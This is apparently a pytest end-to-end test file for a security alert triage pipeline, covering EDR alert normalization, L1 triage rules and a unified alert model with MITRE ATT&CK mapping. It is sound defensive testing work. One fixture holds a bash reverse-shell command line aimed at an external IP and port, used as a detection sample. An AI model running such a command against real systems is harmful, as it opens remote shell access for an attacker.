"""
端到端测试 — 验证完整研判管线
从文件导入 → 归一化 → L1初筛 → 结果输出
"""

import json
import sys
from pathlib import Path

import pytest

# 确保项目根目录在path中
project_root = Path(__file__).parent.parent
sys.path.insert(0, str(project_root))

from src.core.models import OCSFSeverityId, TriageVerdict, UnifiedAlert
from src.normalizer.engine import NormalizationEngine
from src.normalizer.plugins.generic_json import GenericJSONPlugin
from src.normalizer.plugins.linux_edr import LinuxEDRPlugin
from src.normalizer.registry import PluginRegistry
from src.triage.orchestrator import L1Engine, L1Result
from src.core.config import TriageConfig


# ==================== Fixtures ====================

@pytest.fixture
def plugin_registry():
    """创建插件注册表"""
    registry = PluginRegistry()
    registry.register(LinuxEDRPlugin())
    registry.register(GenericJSONPlugin())
    return registry


@pytest.fixture
def engine(plugin_registry):
    """创建归一化引擎"""
    return NormalizationEngine(registry=plugin_registry)


@pytest.fixture
def l1_engine():
    """创建L1初筛引擎"""
    return L1Engine(TriageConfig())


@pytest.fixture
def reverse_shell_alert() -> dict:
    """Linux反弹Shell告警样本"""
    return {
        "alert_id": "EDR-TEST-001",
        "alert_title": "Reverse Shell Detected",
        "description": "Bash reverse shell to external C2",
        "timestamp": "2026-03-05T08:15:32Z",
        "severity": "critical",
        "event_type": "process_execution",
        "hostname": "prod-web-03",
        "host_ip": "10.0.1.15",
        "os": "linux",
        "process": {
            "name": "bash",
            "pid": 28472,
            "cmd_line": "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1",
            "exe": "/usr/bin/bash",
            "user": "www-data",
            "parent": {
                "name": "python3",
                "pid": 28100,
                "cmdline": "python3 /var/www/app/server.py"
            }
        },
        "connection": {
            "src_ip": "10.0.1.15",
            "dst_ip": "203.0.113.50",
            "dst_port": 4444,
            "protocol": "tcp",
            "direction": "outbound"
        },
        "ioc": ["203.0.113.50"],
        "tags": ["reverse_shell", "c2"],
    }


@pytest.fixture
def benign_alert() -> dict:
    """良性告警样本"""
    return {
        "alert_id": "EDR-TEST-002",
        "alert_title": "Process Execution",
        "severity": "low",
        "event_type": "process_execution",
        "hostname": "dev-test-01",
        "host_ip": "10.0.2.100",
        "os": "linux",
        "process": {
            "name": "apt-get",
            "pid": 1234,
            "cmd_line": "apt-get update",
            "user": "root"
        },
    }


# ==================== 归一化测试 ====================

class TestNormalization:
    """归一化模块测试"""

    def test_linux_edr_plugin_detection(self, plugin_registry, reverse_shell_alert):
        """测试Linux EDR插件自动检测"""
        plugin = plugin_registry.find_plugin(reverse_shell_alert)
        assert plugin.source_type == "linux_edr"

    def test_normalize_reverse_shell(self, engine, reverse_shell_alert):
        """测试反弹Shell告警归一化"""
        alert = engine.normalize_single(reverse_shell_alert)

        assert isinstance(alert, UnifiedAlert)
        assert alert.finding_title == "Reverse Shell Detected"
        assert alert.severity_id == OCSFSeverityId.CRITICAL
        assert alert.process.name == "bash"
        assert "/dev/tcp" in alert.process.cmd_line
        assert alert.process.parent.name == "python3"
        assert alert.dst_endpoint.ip == "203.0.113.50"
        assert alert.dst_endpoint.port == 4444
        assert alert.device.name == "prod-web-03"
        assert "203.0.113.50" in alert.ioc_list

    def test_normalize_batch(self, engine, reverse_shell_alert, benign_alert):
        """测试批量归一化"""
        alerts, failures = engine.normalize_batch(
            [reverse_shell_alert, benign_alert]
        )
        assert len(alerts) == 2
        assert len(failures) == 0

    def test_file_import(self, engine):
        """测试文件导入"""
        fixture_path = project_root / "tests" / "fixtures" / "linux_edr_alert.json"
        if fixture_path.exists():
            alerts, failures = engine.import_from_file(str(fixture_path))
            assert len(alerts) > 0
            assert alerts[0].finding_title  # 有标题

    def test_generic_json_fallback(self, engine):
        """测试通用JSON兜底插件"""
        unknown_alert = {
            "title": "Some Alert",
            "severity": "medium",
            "source_ip": "192.168.1.100",
            "timestamp": "2026-03-05T10:00:00Z",
        }
        alert = engine.normalize_single(unknown_alert)
        assert isinstance(alert, UnifiedAlert)
        assert alert.finding_title == "Some Alert"

    def test_alert_serialization(self, engine, reverse_shell_alert):
        """测试告警序列化"""
        alert = engine.normalize_single(reverse_shell_alert)
        json_str = alert.to_json()
        data = json.loads(json_str)
        assert "alert_id" in data
        assert "finding_title" in data


# ==================== L1 初筛测试 ====================

class TestL1Triage:
    """L1初筛引擎测试"""

    def test_reverse_shell_detection(self, engine, l1_engine, reverse_shell_alert):
        """测试反弹Shell规则检测"""
        alert = engine.normalize_single(reverse_shell_alert)
        result = l1_engine.triage(alert)

        assert isinstance(result, L1Result)
        assert result.needs_l2 is True
        assert "linux_reverse_shell" in result.matched_rules
        assert result.priority >= 5

    def test_known_false_positive(self, engine, l1_engine, benign_alert):
        """测试已知误报过滤"""
        alert = engine.normalize_single(benign_alert)
        result = l1_engine.triage(alert)

        assert result.is_known_fp is True
        assert result.verdict == TriageVerdict.FALSE_POSITIVE

    def test_low_severity_no_escalation(self, engine, l1_engine):
        """测试低严重度不升级"""
        alert_data = {
            "alert_title": "Informational Log",
            "severity": "info",
            "hostname": "monitor-01",
            "os": "linux",
            "process": {"name": "sshd", "cmd_line": "sshd: user [priv]"},
        }
        alert = engine.normalize_single(alert_data)
        result = l1_engine.triage(alert)

        assert result.priority < 5
        # 如果没有匹配规则且优先级低, 不升级
        if not result.matched_rules:
            assert result.needs_l2 is False


# ==================== 数据模型测试 ====================

class TestDataModel:
    """UnifiedAlert数据模型测试"""

    def test_create_empty_alert(self):
        """测试创建空告警"""
        alert = UnifiedAlert()
        assert alert.alert_id  # 自动生成UUID
        assert alert.class_uid == 2001  # Security Finding

    def test_add_mitre_mapping(self):
        """测试添加ATT&CK映射"""
        alert = UnifiedAlert()
        alert.add_mitre_mapping(
            tactic_id="TA0002",
            tactic_name="Execution",
            technique_id="T1059",
            technique_name="Command and Scripting Interpreter",
            sub_technique_id="T1059.004",
            sub_technique_name="Unix Shell",
        )
        assert len(alert.mitre_attack) == 1
        assert alert.mitre_attack[0].tactic_id == "TA0002"

    def test_add_response_action(self):
        """测试添加响应动作"""
        alert = UnifiedAlert()
        action = alert.add_response_action("isolate_host", "prod-web-03", "high")
        assert action.action_type == "isolate_host"
        assert action.risk_level == "high"
        assert len(alert.response_actions) == 1

    def test_severity_label(self):
        """测试严重级别标签"""
        alert = UnifiedAlert()
        alert.severity_id = OCSFSeverityId.CRITICAL
        assert alert.severity_label == "Critical"
